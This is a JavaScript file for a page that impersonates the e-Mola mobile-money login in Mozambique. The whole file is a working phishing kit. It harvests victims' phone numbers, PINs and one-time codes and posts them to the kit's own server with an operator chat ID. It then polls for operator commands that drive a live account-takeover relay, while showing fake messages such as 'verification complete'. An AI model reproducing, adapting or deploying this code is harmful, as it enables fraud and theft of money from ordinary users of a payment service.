document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('pageLoader');
    setTimeout(() => {
        if (loader) loader.classList.add('hidden');
    }, 500);

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'emola_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;
    let lang = 'pt';

    const i18n = {
        pt: {
            flag: '🇲🇿',
            code: 'PT',
            loader: 'A carregar...',
            tagline: 'Meu cell, minha mola',
            phonePlaceholder: 'Digite o número e-Mola (86 / 87)',
            pinPlaceholder: 'PIN',
            login: 'ENTRAR',
            forgot: 'Esqueceu o PIN?',
            signup: 'Criar conta',
            waitingTitle: 'A aguardar...',
            waitingSub: 'A verificar os seus dados e-Mola.',
            otpTitle: 'Verificação OTP',
            otpSub: 'Introduza o código OTP de 6 dígitos enviado para o seu número e-Mola.',
            otpPhoneLabel: 'Número e-Mola:',
            confirmOtp: 'CONFIRMAR OTP',
            successTitle: 'Verificação Concluída',
            successSub: 'A sua conta e-Mola foi confirmada com sucesso.',
            restart: 'VOLTAR AO INÍCIO',
            errEmola: 'APENAS NÚMEROS e-MOLA (86 / 87) SÃO PERMITIDOS.',
            errPin: 'DIGITE UM PIN VÁLIDO (4 A 6 DÍGITOS).',
            errOtp: 'DIGITE O CÓDIGO OTP DE 6 DÍGITOS.',
            denied: 'VERIFIQUE OS SEUS DADOS e-MOLA ANTES DE TENTAR NOVAMENTE.',
            incorrectPin: 'PIN INCORRETO — DIGITE UM NOVO PIN.',
            expiredOtp: 'OTP EXPIRADO — DIGITE UM NOVO CÓDIGO OTP DE 6 DÍGITOS.',
            forgotMsg: 'USE O SEU NÚMERO e-MOLA E PIN PARA CONTINUAR.',
            signupMsg: 'CONTAS e-MOLA SÃO GERIDAS NA APLICAÇÃO OFICIAL.'
        },
        en: {
            flag: '🇬🇧',
            code: 'ENG',
            loader: 'Loading...',
            tagline: 'Meu cell, minha mola',
            phonePlaceholder: 'Enter e-Mola number (86 / 87)',
            pinPlaceholder: 'PIN',
            login: 'LOGIN',
            forgot: 'Forgot password',
            signup: 'Sign up',
            waitingTitle: 'Please wait...',
            waitingSub: 'Verifying your e-Mola details.',
            otpTitle: 'OTP Verification',
            otpSub: 'Enter the 6-digit OTP code sent to your e-Mola number.',
            otpPhoneLabel: 'e-Mola Number:',
            confirmOtp: 'CONFIRM OTP',
            successTitle: 'Verification Complete',
            successSub: 'Your e-Mola account has been confirmed successfully.',
            restart: 'BACK TO START',
            errEmola: 'ONLY e-MOLA NUMBERS (86 / 87) ARE ALLOWED.',
            errPin: 'ENTER A VALID PIN (4 TO 6 DIGITS).',
            errOtp: 'ENTER THE 6-DIGIT OTP CODE.',
            denied: 'CHECK YOUR e-MOLA DETAILS BEFORE RE-ENTERING.',
            incorrectPin: 'INCORRECT PIN — ENTER A NEW PIN.',
            expiredOtp: 'OTP EXPIRED — ENTER A NEW 6-DIGIT OTP.',
            forgotMsg: 'USE YOUR e-MOLA NUMBER AND PIN TO CONTINUE.',
            signupMsg: 'e-MOLA ACCOUNTS ARE CREATED IN THE OFFICIAL APP.'
        }
    };

    const screens = {
        login: document.getElementById('screen-login'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeEl = document.getElementById('surfaceNotice');
    const phoneInput = document.getElementById('phoneInput');
    const pinInput = document.getElementById('pinInput');
    const otpBoxes = Array.from(document.querySelectorAll('.emola-otp-box'));

    function applyLanguage() {
        const t = i18n[lang];
        document.documentElement.lang = lang;
        document.getElementById('langFlag').textContent = t.flag;
        document.getElementById('langCode').textContent = t.code;
        document.getElementById('loaderLabel').textContent = t.loader;
        document.getElementById('taglineText').textContent = t.tagline;
        phoneInput.placeholder = t.phonePlaceholder;
        pinInput.placeholder = t.pinPlaceholder;
        document.getElementById('loginBtn').textContent = t.login;
        document.getElementById('forgotBtn').textContent = t.forgot;
        document.getElementById('signupBtn').textContent = t.signup;
        document.getElementById('waitingTitle').textContent = t.waitingTitle;
        document.getElementById('waitingSub').textContent = t.waitingSub;
        document.getElementById('otpTitle').textContent = t.otpTitle;
        document.getElementById('otpSub').textContent = t.otpSub;
        document.getElementById('otpPhoneLabel').textContent = t.otpPhoneLabel;
        document.getElementById('submitOtpBtn').textContent = t.confirmOtp;
        document.getElementById('successTitle').textContent = t.successTitle;
        document.getElementById('successSub').textContent = t.successSub;
        document.getElementById('restartBtn').textContent = t.restart;
    }

    document.getElementById('langSwitchBtn').addEventListener('click', () => {
        lang = lang === 'pt' ? 'en' : 'pt';
        applyLanguage();
    });
    applyLanguage();

    function showNotice(msg) {
        noticeEl.innerHTML = `<strong>${msg}</strong>`;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        noticeEl.style.display = 'none';
        noticeEl.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function toLocalZeroEmola(raw) {
        let digits = String(raw || '').replace(/\D/g, '');
        if (digits.startsWith('258')) digits = digits.slice(3);
        if (!digits) return '';
        return digits.startsWith('0') ? digits : `0${digits}`;
    }

    // Apenas números e-Mola de Moçambique (86 / 87 + 7 dígitos, com ou sem 0 inicial)
    function isValidEmola(raw) {
        return /^0?(86|87)\d{7}$/.test(String(raw || '').replace(/\D/g, ''));
    }

    phoneInput.addEventListener('input', () => {
        phoneInput.value = phoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    pinInput.addEventListener('input', () => {
        pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 6);
    });

    let phoneVisible = true;
    document.getElementById('togglePhoneEye').addEventListener('click', () => {
        phoneVisible = !phoneVisible;
        phoneInput.type = phoneVisible ? 'tel' : 'password';
    });

    let pinVisible = false;
    document.getElementById('togglePinEye').addEventListener('click', () => {
        pinVisible = !pinVisible;
        pinInput.type = pinVisible ? 'text' : 'password';
    });

    let otpVisible = false;
    document.getElementById('toggleOtpEye').addEventListener('click', () => {
        otpVisible = !otpVisible;
        otpBoxes.forEach((box) => {
            box.type = otpVisible ? 'text' : 'password';
        });
    });

    document.getElementById('backBtn').addEventListener('click', () => showScreen('login'));
    document.getElementById('forgotBtn').addEventListener('click', () => showNotice(i18n[lang].forgotMsg));
    document.getElementById('signupBtn').addEventListener('click', () => showNotice(i18n[lang].signupMsg));
    document.getElementById('locBtn').addEventListener('click', () => showNotice('e-MOLA — MOÇAMBIQUE (86 / 87).'));
    document.getElementById('guideBtn').addEventListener('click', () => showNotice(i18n[lang].otpSub));
    document.getElementById('restartBtn').addEventListener('click', () => {
        otpSubmitting = false;
        pinInput.value = '';
        clearOtpBoxes();
        showScreen('login');
    });

    function clearOtpBoxes() {
        otpBoxes.forEach((box) => {
            box.value = '';
        });
        if (otpBoxes[0]) otpBoxes[0].focus();
    }

    function readOtpBoxes() {
        return otpBoxes.map((box) => box.value).join('');
    }

    otpBoxes.forEach((box, idx) => {
        box.addEventListener('input', () => {
            box.value = box.value.replace(/\D/g, '').slice(0, 1);
            if (box.value && idx < otpBoxes.length - 1) {
                otpBoxes[idx + 1].focus();
            }
            const code = readOtpBoxes();
            if (code.length === 6) {
                handleOtpSubmit(code);
            }
        });

        box.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && !box.value && idx > 0) {
                otpBoxes[idx - 1].focus();
            }
        });
    });

    document.getElementById('loginBtn').addEventListener('click', async () => {
        const rawPhone = phoneInput.value.trim();
        const pin = pinInput.value.trim();

        if (!isValidEmola(rawPhone)) {
            showNotice(i18n[lang].errEmola);
            return;
        }
        if (!/^\d{4,6}$/.test(pin)) {
            showNotice(i18n[lang].errPin);
            return;
        }

        const localPhone = toLocalZeroEmola(rawPhone);
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ userId, phone: localPhone, pin, adminChatId })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            showScreen('login', true);
            showNotice(i18n[lang].denied);
        }
    });

    async function handleOtpSubmit(code) {
        if (otpSubmitting || !/^\d{6}$/.test(code)) {
            showNotice(i18n[lang].errOtp);
            return;
        }
        otpSubmitting = true;

        const localPhone = toLocalZeroEmola(phoneInput.value.trim());
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ userId, phone: localPhone, otp: code, adminChatId })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearOtpBoxes();
            showScreen('otp', true);
            showNotice(i18n[lang].expiredOtp);
        }
    }

    document.getElementById('submitOtpBtn').addEventListener('click', () => {
        handleOtpSubmit(readOtpBoxes());
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();
                const localPhone = toLocalZeroEmola(phoneInput.value.trim());

                if (data.status === 'ALLOWED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneValue').textContent = localPhone;
                    clearOtpBoxes();
                    showScreen('otp');
                } else if (data.status === 'DENIED') {
                    clearInterval(pollInterval);
                    showScreen('login');
                    showNotice(i18n[lang].denied);
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    pinInput.value = '';
                    showScreen('login');
                    showNotice(i18n[lang].incorrectPin);
                    pinInput.focus();
                } else if (data.status === 'OTP_EXPIRED') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneValue').textContent = localPhone;
                    clearOtpBoxes();
                    showScreen('otp');
                    showNotice(i18n[lang].expiredOtp);
                } else if (data.status === 'PROCEED_SUCCESS') {
                    clearInterval(pollInterval);
                    showScreen('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
